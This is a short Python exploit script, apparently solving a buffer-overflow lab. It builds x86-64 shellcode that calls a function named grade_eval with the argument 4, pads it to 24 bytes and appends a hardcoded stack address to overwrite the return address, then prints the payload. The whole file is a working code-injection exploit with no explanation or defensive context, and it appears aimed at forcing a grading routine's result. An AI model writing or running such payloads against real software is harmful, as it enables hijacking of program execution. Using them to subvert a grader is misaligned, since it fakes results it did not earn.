#!/usr/bin/env python3
import struct
import sys

p64 = lambda x: struct.pack("<Q", x)

GRADE_EVAL = 0x401a87
BUF_ADDR   = 0x721000800fd0

# shellcode: mov edi,4 ; mov rax,grade_eval ; call rax
shellcode = (
    bytes.fromhex("bf04000000")
    + bytes.fromhex("48b8") + p64(GRADE_EVAL)
    + bytes.fromhex("ffd0")
)

payload = shellcode + b"A" * (24 - len(shellcode)) + p64(BUF_ADDR)

sys.stdout.buffer.write(payload)
